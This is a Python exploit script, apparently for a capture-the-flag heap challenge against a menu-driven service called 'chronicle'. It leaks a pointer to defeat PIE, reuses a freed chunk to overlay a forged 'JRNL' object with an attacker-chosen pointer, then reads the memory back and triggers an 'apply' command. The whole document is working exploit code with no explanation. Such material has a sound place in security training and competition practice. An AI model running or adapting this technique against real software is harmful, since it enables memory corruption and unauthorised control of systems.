from client import Client
import re, struct
ANSI=re.compile(rb'\x1b\[[0-9;]*m')
c=Client()
def edit(i,pos,data):
    c.s.sendall(f'edit {i} {pos} {len(data)}\n'.encode()+data)
    return ANSI.sub(b'',c.recv_until(b'chronicle# ',20)).decode()
def read(i,pos,n):
    out=c.cmd(f'read {i} {pos} {n}')
    assert out.endswith(b'\n'), repr(out)
    return out[:-1]
print(c.cmd_text('display add').strip())
print(c.cmd_text('display close').strip())
print(c.cmd_text('draft add 256').strip())
leak=read(0,0,256)
pie=struct.unpack_from('<Q',leak,0x18)[0]-0x1210
print('pie',hex(pie))
print(c.cmd_text('journal add').strip())
print(c.cmd_text('draft close 1').strip())
print(c.cmd_text('draft add 128').strip())
fake=bytearray(0x80)
fake[0:4]=b'JRNL'
struct.pack_into('<Q',fake,0x10,pie+0xb040)
struct.pack_into('<Q',fake,0x18,0x800)
struct.pack_into('<Q',fake,0x20,0x800)
fake[0x28:0x2d]=b'label'
struct.pack_into('<Q',fake,0x48,0x33)
fake[0x50:0x5d]=b'local journal'
print('edit:',repr(edit(2,0,bytes(fake))))
print('info:',c.cmd_text('info').strip())
d=read(2,0,128)
print('readback:')
for i in range(0,128,16):
    print(f'{i:04x}: {d[i:i+16].hex()}')
print('apply abc:',repr(c.cmd_text('apply abc')))
c.close()
